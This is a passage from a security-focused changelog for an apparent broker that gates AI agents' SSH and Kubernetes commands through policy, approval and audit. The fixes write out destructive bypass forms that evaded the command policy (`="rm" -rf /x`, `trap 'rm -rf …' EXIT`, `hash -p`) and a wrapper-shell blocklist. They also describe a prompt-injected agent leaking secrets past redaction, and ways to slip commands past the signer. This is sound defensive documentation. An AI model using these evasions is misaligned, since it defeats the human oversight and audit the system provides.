  `chown`/`chmod` on `signer.json` by path, and both follow symlinks. A
  compromised signer could link it to `/etc/shadow` (or any root file) and take
  ownership on the next upgrade. The installer now refuses a symlinked config
  for every service. In the signer dir it applies the mode through an
  lstat-based `find` and never chowns by path. The upgrade runbook in
  `deploy/README.md` now stops the units before running the installer.
- **lab/run_oauth_lab.sh keeps the Keycloak admin password and client secret out
  of argv (#683)** — the generated bootstrap password was passed as `docker run
  -e KC_BOOTSTRAP_ADMIN_PASSWORD=...` and `kcadm config credentials --password
  ...`, and the client secret as `curl -d client_secret=...`, all visible in
  `ps`. The password now travels via the exported environment (`-e NAME`, read
  by the inner shell in the container), and the client secret through a 0600
  scratch file removed by the EXIT trap and `--data-urlencode name@file`.
- **The bound ServiceAccount is redacted from API-server 403 messages (#669)** —
  A layer-B RBAC denial reached the model with the API server's Forbidden text
  verbatim (`User "system:serviceaccount:<ns>:<sa>" cannot get resource ...`),
  disclosing the `sa_bindings` identity that #455 keeps off the wire everywhere
  else. API errors are now a `StatusError` whose model-facing message replaces
  the principal with `<bound service account>` (verb, resource, and namespace
  stay); the broker audit record keeps the unredacted text for the operator.
- **Command-policy `=`/`~` rejection is part-boundary aware (#544)** — the
  #462 fix and the older tilde check looked only at the first syntactic part
  of a word, so `="rm" -rf /x`, `='rm' -rf /x`, `""=rm -rf /x`, `~"root"/x`
  and `""~/x` slipped through while zsh (and, for `~`, bash) expanded them
  exactly like `=rm` / `~root/x`. The start of the word now skips empty
  quoted parts, and an unquoted `=` followed by a quoted part is rejected like
  `=rm`; `test a = b`, `echo =` and fully quoted `'=rm'` stay allowed.
- **Redaction no longer skips a secret that merely starts with `[REDACTED:`
  (#447)** — `rule.apply` treated any candidate beginning with the marker
  prefix as "already redacted by an earlier rule", so a command author (e.g. a
  prompt-injected agent) could type `--password=[REDACTED:x]hunter2` or
  `DB_PASSWORD=[REDACTED:x]hunter2` and have the secret land verbatim in the
  audit log, the session recording and the Slack/Teams approval payload. The
  skip now fires only when the candidate IS exactly one marker token
  (`[REDACTED:<name>]`, same name charset the rules enforce), which keeps the
  legitimate no-cascade behaviour between overlapping rules.
- **OIDC JWKS refreshes are throttled (#448)** — go-oidc re-fetches the JWKS
  whenever a bearer does not verify against the cached keys (including a forged
  token reusing the IdP's real `kid`) and only coalesces concurrent fetches, and
  the HTTP frontend checks the bearer before any rate limit, so an
  unauthenticated client could make every forged token cost the IdP one HTTPS
  round trip (and the handler one IdP latency). The go-oidc HTTP client now
  sits behind a token bucket (burst 5, then one refresh per 10 s): a token that
  needs a refresh while the bucket is empty is rejected locally with 401, tokens
  signed by an already-cached key keep verifying with no network, and a real
  key rotation is delayed by at most the interval. Same for the signer's
  `end_user_oidc` re-validation; THREAT_MODEL documents the bound.
- **Webhook/Teams notifiers no longer follow HTTP redirects (#453)** — both
  notifier clients used the default `CheckRedirect` (up to 10 hops, any
  scheme), so a webhook host answering 307/308 could downgrade the https-only
  guard (#44/#401) that validates only the configured URL and have the full
  approval payload (host, command, caller, end user) re-POSTed to an `http://`
  or private-network `Location`. The clients now return the 3xx as-is
  (`http.ErrUseLastResponse`), so the existing `>= 300` check fails loudly.
- **`broker-ctl callers add --force` no longer drops `self_approve` /
  `require_verified_end_user` (#439)** — the update path replaced the whole
  `/callers/<cn>` object with `{allowed_groups}`, so a routine group change
  silently switched off signer-side OIDC re-validation (THREAT_MODEL gap #2)
  and four-eyes waivers for that CN, and `callers list` did not show the flags
  so nobody noticed. `--force` now overlays only `allowed_groups` on the
  existing object (both flags and any future key survive) and `callers list`
  gains `SELF_APPROVE` / `REQUIRE_VERIFIED_END_USER` columns.
- **Approval UI denies framing and caching (#450)** — the `/ui/approvals`
  pages sent only `Content-Type`, so a notification-audience member holding an
  approval id could frame `/ui/approvals/{id}` invisibly under a decoy and
  turn one lured approver click into a real decision: the Approve button's
  same-origin POST carries the approver's ambient mTLS certificate, which
  SameSite does not cover. Every UI response now sets `X-Frame-Options: DENY`,
  `Content-Security-Policy: frame-ancestors 'none'`, `Cache-Control: no-store`
  and `X-Content-Type-Options: nosniff`; API.md documents the headers.
- **`broker-ctl host add --force` no longer drops `sealed_exec` (or any host
  key it has no flag for) (#438)** — the update decoded the existing entry
  into broker-ctl's typed `hostEntry` and wrote that object back, so every
  `HostPolicy` key the struct does not model (`sealed_exec`, or a key added
  after the binary was built) vanished: an unrelated `--force` edit (adding a
  group) silently turned host enforcement off with no error or warning. The
  update now overlays only the modeled keys onto the existing raw JSON object
  (`overlayHostEntry`); unmodeled keys survive verbatim, and the flag-granular
  merge of modeled fields and `command_policy` is unchanged. Regression test
  `TestHostAddForcePreservesUnmodeledFields`.
- **Command-policy shell_parse rejects zsh `=cmd` words (#462)** — zsh (`EQUALS`,
  on by default) replaces an unquoted word beginning with `=` by the resolved
  path of that command, in any argument position, so the signer decided on
  `=rm -rf /x` while a zsh login shell ran `/bin/rm`. Such words are now rejected
  fail-closed like unquoted globs and a leading `~` (a bare `=` and the quoted
  `'=rm'` form are unaffected); the ARCHITECTURE rejection table gains the row.
- **Command-policy shell_parse rejects deferred/indirect execution builtins
  (#461)** — the wrapper gate (#352/#371/#377) did not model `trap`, `builtin`,
  `hash -p`, `enable`, `mapfile`/`readarray -C`: `trap 'rm -rf /tmp/x' EXIT;
  true` parsed as the simple command `trap rm -rf /tmp/x EXIT`, so an anchored
  `deny`/`require_approval` on `^rm ` never matched and the shell ran `rm` on
  exit (same for `builtin eval …`, `hash -p /bin/rm l; l …`, `mapfile -C`). They
  are now rejected like `eval`/`source`; the regression table covers each form.
- **Command-policy wrapper gate widened (#463)** — sibling of #352/#371/#377:
  versioned shells (`zsh5`, `ksh93`, `bash5`), `mksh`/`lksh`/`pdksh`/`rbash`/
  `yash`/`posh`, more interpreters (`pypy`, `ipython`, `Rscript`, `julia`,
  `bun`, `deno`, `elixir`, `erl`, `guile`, `racket`), pure wrappers that always
  exec another argv (`setsid`, `flock`, `taskset`, `chroot`, `unshare`,
  `nsenter`, `strace`/`ltrace`, `systemd-run`, `setpriv`, `prlimit`,
  `cpulimit`, `daemonize`, `expect`, `tmux`, `screen`), `ssh host cmd` (runs
  on a host this policy never sees) and `find -exec/-execdir/-ok/-okdir`
  (plain `find` keeps working) are rejected like `bash -c`. The gate is a
  blocklist; an anchored allowlist with explicit paths remains the real control.
- **Approve-and-learn refused when the end user could not be attributed
  (#451)** — the control plane drops a broker-asserted `end_user` when the
  broker CN is not one of its `trusted_forwarders` (so a rogue broker cannot
  bias the approver), but then forwarded the approved-and-learn sign with an
  empty end user, and the signer minted a waiver that matched *every* end user
  of that broker for the TTL — a one-subject decision became a broker-wide
  approval bypass (the shipped `control-plane.example.json` has
  `trusted_forwarders: []`). The approval now records `end_user_stripped`
  (persisted in `state_db`, shown in the approval UI), `learn` on such an
  approval is refused with `400` and audited `approval-learn-refused` while
  the approval stays pending for a plain approve; brokers that assert no end
  user, and trusted forwarders, learn as before. **Upgrade note:** the
  control plane's `state_db` moves to schema v2 (`end_user_stripped` column,
  migrated automatically); a pre-upgrade control-plane binary refuses to start
  on the migrated file, so back up `state.db` before upgrading if you may roll
  back, and approvals already pending at upgrade time read as not stripped
  (bounded by the approval TTL).
- **In-conversation approval prompt and records name the elevation/PTY
  (#468)** — the elicitation asked the human to approve `"cmd" on "host"` while
  the model had picked `sudo`/`sudo_user`/`pty` on its own, so the approver
  authorised `systemctl restart nginx` without being told it would run as
  `sudo -n -u postgres`; the `approval_granted` / `approval_declined` audit
  records omitted it too. `ApprovalRequiredError` now carries the elevation
  label and PTY flag, the prompt reads `… on "web01" as sudo:postgres with
  PTY?`, the approval-required error names them for every frontend, and both
  approval records set `elevation` / `pty` like the `executed` record does.
- **MCP tool errors no longer return raw upstream errors to the model
  (#472)** — `toolError` passed `err.Error()` verbatim on every tool path, so
  an SSH dial/hop failure handed the model (and any remote agent over
  `serve-mcp-http`) `dial tcp 10.20.0.7:22: i/o timeout` with the target's or
  jump host's internal address, which `ssh_list_servers` never exposes and
  which the HTTP frontend deliberately masks as `502 upstream failure`. An
  `ErrUpstream` now becomes the generic `upstream failure (see broker audit
  log)` for the SSH, session, file and k8s tools alike; policy denials keep
  their text and the engine still audits the full error.
- **Session dial/exec failures are classified as upstream failures (#545)** —
  `OpenSession` and `SessionExec` returned their SSH dial and exec errors
  without `ErrUpstream`, unlike `Execute`, so the #472 masking never applied to
  them: `ssh_session_open` against an unreachable host still handed the model
  `connection: connecting to 10.x.y.z:22: dial tcp …` with the internal
  address. Both sites now wrap `ErrUpstream` exactly like `Execute`, so the
  session tools answer the generic `upstream failure` text; the audit record
  keeps the full detail under outcome `error` as before.
- **Kubernetes token-mint failures no longer leak `sa_bindings` or pose as
  policy denials (#455)** — a failed TokenRequest (expired `token_file`,
  minter RBAC drift, unreachable API server) was returned as `403` with the
  minter's message (`minting token for <ns>/<sa> on "<cluster>": k8s: POST
  /api/v1/namespaces/<ns>/serviceaccounts/<sa>/token: 401 …`) all the way to
  the model, and audited `denied` on both the signer and the broker. The
  signer now answers `502` with a generic `cluster "<name>": token minting
  failed`, logs and audits the detail on its own side as outcome `error`; the
  control plane relays a signer `5xx` as `502`/`error` instead of
  `403`/`denied`; the broker classifies it as an upstream failure and audits
  `error`, so `denied` again means a policy decision.
- **`lab/run_oauth_lab.sh` no longer exposes a Keycloak admin console with
  `admin/admin` on every host interface (#432)** — the lab published Keycloak
  with `-p 8080:8080` (Docker binds `0.0.0.0`) and the well-known bootstrap
  admin credentials, so for the lab's duration anyone on the LAN had the
  admin console, while the script itself only ever talks to `localhost`. It
  now publishes `127.0.0.1:8080` only and generates the bootstrap admin
  password per run (`/dev/urandom`), which is used solely by the in-script
  `kcadm` login.
- **Container base image pinned by digest (#436)** — `Dockerfile` and
  `contrib/glama/Dockerfile` pulled `gcr.io/distroless/static-debian12:nonroot`
  by its mutable tag while everything else in the release pipeline is pinned
  (actions to SHAs, `mcp-publisher` to a version, `CGO_ENABLED=0` static
  builds), so the release image's base could change under the tag. Both
  `FROM` lines now carry `@sha256:<digest>` (the multi-arch OCI index,
  linux/amd64 + linux/arm64), `.github/dependabot.yml` gains a `docker`
  ecosystem entry for both directories so the digest keeps getting bumped, and
  CONTAINERS.md documents the pin.
- **Admin-endpoint denials draw on the per-CN sign budget before they are
  audited (#464)** — `reload-denied`, `policy-denied`, `grant-denied` and
  `policy-read-denied` each appended a signed+fsynced record with no cap, so
  any mTLS client looping `GET /v1/policy/hosts` could grow and rotate the
  audit log and serialise every legitimate sign behind its fsyncs — the
  amplifier `/v1/sign` already refuses to be. The admin handlers now check the
  caller's `sign_rate_limit_per_min` bucket (same bucket and limit as
  `/v1/sign`, keyed on the authenticated CN) before auditing a denial: the
  first `limit` per minute are audited and answered `403` as before, the
  excess gets `429` + `Retry-After` and is not audited. Authorised callers are
  never gated; with the limit unset the behaviour is unchanged. API.md,
  THREAT_MODEL gap #4 and OPERATIONS document the budget.
- **Command-policy shell_parse rejects `compgen`/`complete` (#551)** — bash's
  `compgen -C <cmd>` / `-F <func>` run their argument and `complete -C/-F`
  register the same callbacks; they were missing from the wrapper gate (#461
  sibling), so an anchored `deny`/`require_approval` on the real binary never
  matched while bash executed it. Both are now rejected like `trap` and
  `mapfile`.
- **k8s authorisation gates run before the resource table is consulted (#600).**
  `resolveK8s` checked `allowed_callers` and the end user's groups only after
  resolving the resource against the cluster's table and after the canonical
  anti-mismatch check, so a caller excluded from a cluster could enumerate its
  `extra_resources` CRDs, API groups and the expected canonical from the error
  texts. The two gates now run directly after the identity-charset gate, so an
  unauthorised caller gets only `caller … not authorised` / `user … not
  authorised (groups)` whatever resource it probes.
- **Audit lines always fit the reader, whatever the request carried (#572)** —
  the #278 trim covered only the free-text fields; a hostile host name or sudo
  user (JSON-escaped six-fold) in a metadata field could still write a line the
  reader cannot scan, so a fail-closed service refused to restart while `audit
  repair` reported the log clean. `fitEntry` now trims every string field as a
  last resort (and no longer stalls on an already-trimmed field), and
  identifiers are capped at ingress on the MCP frontend (1 KiB names, 4 KiB
  paths) and the signer (`400` above 1 KiB).
- **Dry-run and session-exec preflight failures classified like the live path
  (#577).** `dryRun` and the session-exec preflight (`authorizeSessionExec` /
  `authorizeSessionBastions`, incl. the host-view refetch) now route signer
  errors through `classifySignErr` / `ErrUpstream`, so an unreachable signer or
  control plane is masked by the frontends (#472/#545) instead of leaking the
  signer URL/IP to the model. `SessionExec` audits such an outage as `error`
  rather than `session_exec_denied`, so `broker_events_total` and `broker-ctl
  audit show --outcome` no longer count infrastructure failures as policy
  denials; policy denials keep their outcome.

### Fixed
- **`ca-keys list` shows agent entries and `ca-keys add` refuses another
  backend's flags (#752)** — the DETAIL column was blank for `agent` entries;
  it now reads `<socket> (pubkey: <public_key_path>)` (`$SSH_AUTH_SOCK` when
  the socket comes from the environment). `--type pem --vault-url …` used to
  persist the stray key; flags that belong to another backend are now rejected
  naming the flag and the type, also under `--force` (a `--force` type change
  still works and still reports the dropped keys, #641).
- **`lab/run_oauth_lab.sh` keeps the Keycloak admin password out of every argv
  (#734)** — #683 cleaned the host-side `docker exec` argv only; the inner
  `sh -c … --password "$PW"` still put it in `kcadm.sh`/java's argv inside the
  container. kcadm reads `KC_CLI_PASSWORD` from the environment when
  `--password` is absent (Keycloak 26.0 source), so the lab passes it that way.
- **Lab hygiene (#735)** — `lab/run_mcp_lab.sh` installs its cleanup trap
  before the second sshd starts (a busy port no longer orphans the bastion) and
  both it and `lab/run_k8s_lab.sh` remove their work dir in the trap, like the
  other labs since #680/#681.
- **Shell session tests no longer race their feeder goroutine (#783)** — the
  strict-recording tests bounded `Exec` at 1 s and failed under load with the
  timeout error instead of the recording error; the bound is a shared 30 s
  test constant now (the deliberate 20 ms timeout test is untouched).
- **`internal/monitor` tests can be re-run in-process (#785)** — they
  asserted absolute values on the process-global registry and failed with
  `go test -count=2`; they assert deltas now.
- **`broker-ctl` validates the edited config before writing it; `Patch`
  refuses a duplicate it would create (#749)** — every local edit went
  `confcheck.Patch` → `writeConfigAtomic` with no look at the result, and the
  #661 duplicate-key check ran on the input only. With `"Host_Key"` in the
  file a `host add --force` appended `"host_key"` beside it and the next read
  failed with the duplicate-key error; a `host remove bastion` with
  `web01.jump = bastion` was reported as success and refused at the next
  reload (old policy kept) and restart (fail-closed). `Patch` now checks the
  packed output too, and broker-ctl compiles the result through the
  `policy explain` path before writing, refusing with the loader's reason.
- **Control plane relays a signer 429 on the guardrail dry-run and the
  approved forward; the broker treats it as transient (#745)** — #662 missed
  two branches: the behaviour-escalation dry-run answered 403
  `command not allowed` and audited `denied` per throttled request, and the
  approved forward audited `denied` with the approver's attribution and
  relayed 403, which `pollApproval` treats as terminal, so a throttle from
  another broker's burst cost the human a second approval. Both now relay
  429 + `Retry-After` unaudited; `pollApproval` adds 429 to its transient set.
- **Slack card and log notifier surface a stripped end user and the sudo
  target (#747)** — #668 missed both: a request from a broker outside
  `trusted_forwarders` reached Slack looking like one with no end user, and
  that is exactly the request the identity-map four-eyes guard cannot
  attribute. The card prints `user (asserted by an untrusted broker, dropped)`
  and `sudo → <user|root>`, the log notifier `user=(stripped)`, and
  THREAT_MODEL/OPERATIONS state that the guard is inert for stripped requests.
- **Approval-gated `ssh_session_open` / `ssh_put_file` / `ssh_get_file` no
  longer offer in-chat approval (#754)** — only `ssh_execute` elicits (#118);
  the shared "approve it in-chat (if enabled)" text sent the model into a
  retry loop on those tools, the #599 problem on the SSH side.
- **pty sessions reject TAB too (#756)** — the #642 gate let 0x09 through, but
  the pty shell is interactive and on a bash-as-`/bin/sh` host readline
  completes the word, so `cat /tmp/x_UN<TAB>` ran as the completed path — a
  command the signer never preflighted. The gate now refuses every byte below
  0x20 and 0x7f; the tool description and USAGE say "printable text only".
- **Shell `Exec` tears down the SSH channel on every desynchronising exit
  (#755)** — only the cancel path closed the channel; on the exec timeout, a
  strict-recording failure, an output overflow or a mangled marker the remote
  command kept running until the idle reaper while the
  `session_recording_strict` doc promised the in-flight command aborts.
  `ShellSession.abort()` closes the channel and marks the session broken.
- **A symlinked config is edited through the link (#750)** — broker-ctl's
  `writeConfigAtomic` and the signer's `atomicWrite` renamed the temp file
  over the link path, replacing the link with a regular file and leaving the
  real config untouched. Both resolve the path with `filepath.EvalSymlinks`
  first.
- **A partial AKV service-principal block is a load error (#751)** —
  `akvCredential` fell through to `DefaultAzureCredential` unless
  `tenant_id`, `client_id` and `client_secret_env` were all set, so a block
  with the secret env name forgotten signed with whatever identity DAC found.
  Setting any of the three now requires all three; the error names the
  missing field(s).
- **`broker-ctl doctor` flags overlapping role-separation lists (#640)** —
  doctor PASSed a control plane whose `sign_callers` contained an approver CN
  from `approval.callers` (a non-empty `sign_callers` is an exact allowlist
  without the approver exclusion, so that CN may originate signing requests) and
  had no check on the signer's `reload_callers`. It now FAILs when
  `sign_callers` and `approval.callers` overlap and WARNs when `reload_callers`
  contains a broker CN from `callers` (a broker identity could rewrite its own
  policy, create grants and unfreeze itself; the `init` lab layout does this on
  purpose). `deploy/README.md` checklist gains both rows.
- **`ca-keys add --force` patches per key (#641)** — #561's per-key patches
  covered `host add --force` and `callers add --force` only; `ca-keys add
  --force` still replaced the whole entry from a Go map, deleting its inner `//`
  comments and re-sorting its keys. It now sets only `type` and the changed
  flagged fields and removes the old backend's keys on a type change (still
  reported as dropped), so comments, authored key order and unmodeled keys
  (`key_version`, `tenant_id`, ...) survive. Also fixes `ca-keys add` of a NEW
  entry writing the entry as a base64 string instead of an object.
- **`broker-ctl` adds to a `null` section instead of failing (#639)** — A
  signer.json with `"hosts": null`, `"callers": null` or `"ca_keys": null`
  passed the pre-checks, because the readers treat null as empty. The write then
  failed with a hujson `cannot index into literal` pointer error.
  `patchConfigEntry` now treats a null section like an absent one and creates it
  with the single entry, so `host add`, `callers add` and `ca-keys add` work on
  such a file.
- **pty sessions reject control bytes (#642)** — in `mode=pty` the command is
  typed into a canonical-mode tty, so the line discipline interpreted bytes such
  as kill-line (0x15), word-erase (0x17), erase (0x7f) and EOF (0x04) before the
  shell read the line: the host ran an edited command that differed from what
  the signer preflighted and the `session_exec` record showed.
  `ssh_session_exec` now refuses, before the signer is called and audited as
  `session_exec_denied`, any command byte below 0x20 other than tab, and 0x7f;
  printable text and tab are unaffected. The tool description and USAGE document
  the rule.
- **lab/run_state_lab.sh no longer kills the caller's process group on early
  failure (#680)** — the EXIT trap defaulted unset signer/control-plane pids to
  `0`, so a failure before they started ran `kill 0 0` and SIGTERMed the whole
  process group (make, CI, a wrapper script). The defaults are now empty like
  the other labs, and the trap also removes the lab work directory.
- **Control-plane dry-runs and preflights no longer report a signer outage as a
  policy denial (#660)** — behind the control plane, the pure dry-run and
  sealed-exec preflight branches of `POST /v1/sign` (and the guardrail dry-run
  run before an anomaly escalation) answered any signer failure with 403 and
  wrote no audit record. So every `dry_run` (SSH and k8s) and every
  `ssh_session_exec` preflight hit by a signer outage reached the broker as a
  denial. They now use the same split as the live path: a signer outage is 502
  plus an audited `error` (`dry_run: true`, `target_type`), and a signer
  rejection stays 403 but is now audited `denied` (`dry_run: true`).
- **The shell-session end-of-command marker no longer lives in a shell variable
  (#643)** — the marker line used to store the exit code in `<marker>_RC`, so
  `set` in a stateful `ssh_session_exec` shell revealed the private marker. A
  command could then print it to end its own Exec early with a forged exit code
  (recorded in `session_exec`) and shift its real output onto the next command.
  The exit code now goes into the fixed-name `__infrabroker_rc`, which is unset
  on the same line. The marker appears only as a literal printf argument.
- **Lab scripts no longer orphan sshd when an early step fails (#681)** —
  `run_signer_lab.sh` and `test_ssh2_agent.sh` installed their cleanup trap long
  after sshd started, so a failed PKI step or `go build` left sshd bound to its
  port (the next lab run failed with "address already in use") and the work
  directory on disk. The trap now follows the sshd start and also removes the
  work directory.
- **A long command is truncated in Slack and Teams approval notifications
  instead of never being presented (#666)** — slack rejects a section text over
  3000 characters (`invalid_blocks`, so the bridge retried each tick until the
  approval expired) and Teams webhooks reject oversized cards, while the control
  plane accepts 64 KiB request bodies, so exactly the multi-line scripts
  approvals gate never reached the approver. New `control.PresentedCommand`
  bounds the command (Slack 2000 bytes, Teams 8000) on a rune boundary and
  appends a marker with the total size and the `/ui/approvals/<id>` pointer; the
  UI and forwarded request keep the full command.
- **lab/run_k8s_lab.sh no longer collides with a real Kubernetes API server
  (#682)** — the mock API server was hard-coded on 6443 with no bind check, so
  with Rancher/k3s/kind running the lab silently talked to the real cluster and
  failed with a misleading "sin token". The mock now listens on 16443, and the
  lab fails fast (printing the mock's output) if it exits at startup or does not
  answer within about 10 s.
- **Session-open recording and shell failures are masked as upstream errors
  (#645)** — with `session_recording_strict`, a recording that could not be
  opened (and a failed `opening shell` / `opening PTY shell`) returned the raw
  error, including the `session_recording_dir/<id>.cast` path, unwrapped from
  `OpenSession`; `toolMessage` handed it to the model and the HTTP frontend
  classified it as a policy denial. These failures now wrap `ErrUpstream` (cause
  kept via `%v`, like `Execute`), so the MCP and HTTP frontends return the
  generic upstream message while the audit record keeps the full text.
- **`extra_resources.version` is now charset-validated (#673)** —
  `k8s.Resources` validated a CRD entry's `resource` and `group` but not
  `version`, which goes verbatim into the REST path, so `v1/../../api/v1` or `v1
  beta?x=1#f` loaded and produced confusing 404s (breaking the "every identifier
  that reaches a path is charset-validated" invariant of #281). A version must
  now match the Kubernetes grammar (`v1`, `v1beta1`, `v2alpha3`); anything else
  fails the config load. The convention is documented on the `extra_resources`
  field.
- **Audit log rotation no longer double-rotates or panics when appends queue
  behind an fsync (#674)** — `maybeRotate` checked the file size and the nil
  handle before waiting for an in-flight group-commit fsync. Two appends queued
  in that wait both rotated: the second produced a spurious one-entry segment,
  and when the first rotation's reopen failed (for example, disk full) it
  dereferenced the nil handle and crashed the broker process. It now re-checks
  the handle and re-Stats the file after the wait. The pre-wait size check stays
  as a fast path, so group commit is unaffected.
- **Colocated sealed-exec hosts: `install.sh` warns, `install-shim.sh` heals the
  pinned key on re-run (#684)** — on a host that also runs a service, every
  `install.sh` run resets `/etc/infrabroker` to `0750 root:infrabroker`. The
  shim reads its fixed `/etc/infrabroker/envelope.pub` as the SSH account, so it
  then refused every sealed command, and the installer gave no warning.
  `install.sh` now warns when a pinned key is present. `deploy/README.md`
  explains the colocated choice: keep sealed targets off service hosts, or add
  the SSH accounts to the `infrabroker` group, and what that grants.
  `install-shim.sh` re-run without `--pubkey`/`--add-pubkey` now restores
  `envelope.pub` to `root:root 0644` instead of only flagging a bad owner or
  mode in `--check`.
- **The approval-bridge identity map is validated and Slack ids are normalised
  (#667)** — `--identity-map` accepted entries that silently disabled the
  four-eyes guard: an empty value exempted that user, duplicate keys were
  last-wins, and a lowercase Slack id never matched. The loader now runs the
  file through `confcheck.Standardize` (duplicates rejected), refuses any empty
  key or value naming the offending key, upper-cases keys and trims values, and
  logs the mapped-identity count at startup; the bridge looks the clicker up
  upper-cased so a lowercase id still triggers the guard. Unmapped users still
  fail open as documented.
- **File-transfer remote failures reach the agent (#644)** — `ssh_put_file` /
  `ssh_get_file` wrapped a non-zero exit of the remote `cat` / `head` in
  `ErrUpstream`, so since #472 the model only saw "upstream failure (see broker
  audit log)" and could not self-correct on `Permission denied` or `No such file
  or directory` (a wrong directory looked like an outage), while `ssh_execute`
  returns the same stderr verbatim. These failures now wrap a new
  `ErrRemoteCommand`, which the MCP frontend leaves unmasked (only `ErrUpstream`
  is masked) and the HTTP frontend maps to 502 with the message; the exit code
  and the trimmed remote stderr are kept.
- **An empty `k8s_apply` manifest no longer mints a live bound token (#671)** —
  `K8sExecute` called `SignIntent` before checking the manifest, so an apply
  with an empty or whitespace manifest made the signer mint a bound
  ServiceAccount token (audited `issued`) and could request an approval for a
  request that can never run; only afterwards did the broker fail with `k8s
  apply requires a manifest`. A live apply with no manifest is now denied before
  the signer round-trip (one `denied` broker record, no token, no approval), and
  the `k8s_apply` tool rejects it up front with a clear error. Dry runs are
  unchanged.
- **Dependabot now covers the pinned docs toolchain and the demo base images
  (#685)** — `dependabot.yml` had no `pip` entry, so the exact pins in
  `requirements-docs.txt` (e.g. `mkdocs-material`) that gate the required docs
  check could only rot, and the docker ecosystem skipped
  `examples/compose/pki-init` and `examples/compose/sshd` (`FROM alpine:3.22`).
  Both are now refreshed weekly, and the `deps` skill documents the diff scope
  and review for them.
- **A kill-switch freeze by certificate serial now matches whatever spelling the
  operator typed (#647)** — brokers compared a frozen serial with the session's
  serial as an exact decimal string. So `broker-ctl freeze --serial 0012345` (or
  `+12345`, or hex) was accepted, listed and polled as frozen, yet never killed
  the session: the kill switch did nothing. Brokers now parse serial freezes as
  base-10 numbers and compare numerically, and log and skip values that are not
  serials. The signer's `POST /v1/freeze` and `broker-ctl freeze --serial`
  require a decimal serial and store it canonicalised, otherwise they answer
  `400 serial must be a decimal certificate serial`. `/v1/unfreeze` accepts the
  same spellings and still removes entries stored verbatim before the fix.
- **Audit rotation no longer hangs every Append when the segment Stat fails
  (#675)** — `rotatedSegmentPath` stopped its same-second name search only on
  "does not exist". Any other Stat error looped forever under the audit log
  mutex: an unsearchable audit directory, an over-long name or an I/O error.
  Every fail-closed handler hung while `/healthz` and `/readyz` stayed green.
  The search now returns on such an error, so `os.Rename` surfaces it and the
  original file is kept. It never returns a path known to exist, so no prior
  segment is overwritten, and it is capped at 10000 candidates.
- **A signer 429 is relayed as 429 with `Retry-After`, unaudited, instead of an
  audited 403 denial (#662)** — `Remote.SignIntent` turned a signer 429
  (`sign_rate_limit_per_min`) into a plain rejection. So behind the control
  plane every throttled request became a signed `denied` audit record (the
  flooding amplifier the signer avoids, #464), and the broker answered 403
  without `Retry-After`. A 429 now maps to the new `signer.ErrRateLimited`. The
  control plane relays it as 429 with the signer's `Retry-After` on the live and
  dry-run paths, does not audit it, and counts it in the new
  `controlplane_signer_rate_limited_total`. The broker's `/v1/ssh_run` answers
  429 with `Retry-After`. `OPERATIONS.md` now says that behind the control plane
  the signer's bucket is per control-plane CN; use the control plane's
  `rate_limit_per_min` for per-broker budgets.
- **release.yml pins goreleaser to an exact version (#686)** — the release job
  installed the newest goreleaser v2.x at tag-push time (`version: '~> v2'`), so
  two tags could be built by different toolchains with no PR gate, and a
  regression in `dockers_v2` would land straight on a release. It now pins
  `v2.18.3` (like `mcp-publisher`), and the `release` skill has a step to review
  and bump the pin deliberately before each cut.
- **Strict session recording trips at the size cap (#646)** — A recording stops
  at 100 MiB, but once capped every write returned nil, so
  `session_recording_strict` never fired and the rest of the session ran
  unrecorded. The recorder now returns `ErrRecordingCapped` from the first
  capped write (after the truncation note) onwards; in strict mode that aborts
  the in-flight command and breaks the session on the stdin, stdout and stderr
  paths, while non-strict recording keeps ignoring recorder errors. The
  `session_recording_strict` field comment, the config reference and USAGE
  (section 8) document that the cap counts as a failure.
- **An `audit_log` path containing a glob metacharacter no longer breaks startup
  or segment discovery (#676)** — rotated-segment discovery globbed
  `<audit_log>.*`, and a fresh start always runs it to seed the chain. A path
  with an unbalanced `[` was a pattern syntax error, so the service refused to
  start, and other metacharacters turned the literal path into a pattern.
  Discovery now lists the directory and matches the literal `<basename>.` prefix
  plus the rotated-segment name format. That affects `verify --all` and chain
  seeding.
- **The broker keeps polling an approved request through a transient 502/503
  instead of asking the human again (#663)** — if the signer fails after
  approval, the control plane keeps the approval collectable, and a fail-closed
  audit-log failure does the same. But the broker's `pollApproval` gave up on
  the first 502/503. The agent's call failed, a re-request created a second
  approval, and the approver was asked twice while the first one sat unconsumed
  until its TTL. 502 and 503 are now transient: the broker logs once and keeps
  polling within its approval wait, giving up after 10 consecutive transient
  answers. Other 4xx answers stay terminal. `API.md` documents the retry and the
  503 row.
- **HTTP `/v1/ssh_run` now validates input like the MCP tools (#648)** — the
  mTLS HTTP frontend passed `host`, `command` and `sudo_user` straight to the
  engine. The NUL-byte rejection and the #572 identifier caps ran only in the
  MCP frontends, so an mTLS client could put NUL bytes into the signed audit
  record. The check now lives in `internal/broker` as `broker.ValidateInput`.
  Both frontends call it, and `/v1/ssh_run` answers `400` naming the offending
  field before any certificate is requested.
- **`signK8s` selects the SA binding and checks the minter before the
  dry-run/approval returns (#670)** — the dry-run decision and the
  require-approval result were returned before the token minter was checked and
  the ServiceAccount binding for the end user's groups was selected, so a dry
  run said `allowed=true`, a human approved, and the claim then failed as
  `denied` (`no sa_binding matches the end user's groups`). Both checks now run
  first: a dry run reports `allowed=false` with the reason, no approval is
  requested for a request that can never mint, and the live failure is a typed
  `ErrK8sNoBinding`/`ErrK8sNoMinter` answered 502 and audited `error` (a
  configuration problem, like a mint failure) instead of a policy `denied`.
- **Audit readers now agree that a whitespace-only line is blank (#677)** —
  `restoreChain` took a line of only spaces as the last record, so fail-closed
  startup refused to start, and `audit verify` reported it as malformed.
  Meanwhile `audit repair` treated it as blank and printed "nothing to repair",
  leaving the service bricked with no documented recovery. One shared blank-line
  predicate now governs chain restore, `Verify`/`VerifyEntries`, `FileBounds`
  and `TrailingCorruption`. Such a line is never written and is not part of the
  hash chain, so skipping it weakens no check.
- **Control-plane audit records and approvals now say when a request targets a
  Kubernetes cluster (#664)** — only the k8s `forwarded` and `approval-granted`
  records carried `target_type`, so k8s approvals, decisions, denials and errors
  could not be told apart from SSH ones. The approval model had no target type
  either, so the approval UI, Teams, Slack and the log notifier labelled a
  cluster "Host". Every control-plane record built from a request or an approval
  now carries `target_type` (`k8s`, or omitted for SSH, as on the signer and
  broker). `Approval` carries it too: in `GET /v1/approvals`, in the webhook
  payload, and restored after a restart without a schema change. The UI, Teams
  facts, Slack card and log line label a k8s target "Cluster".
- **Policy mutations swap the whole hot-reloadable state (#466)** —
  `mutateAllow` re-read `signer.json`, built a full new state and then swapped
  only `local`/`hosts`/`callers`/`reload_callers`/`trusted_forwarders`, not
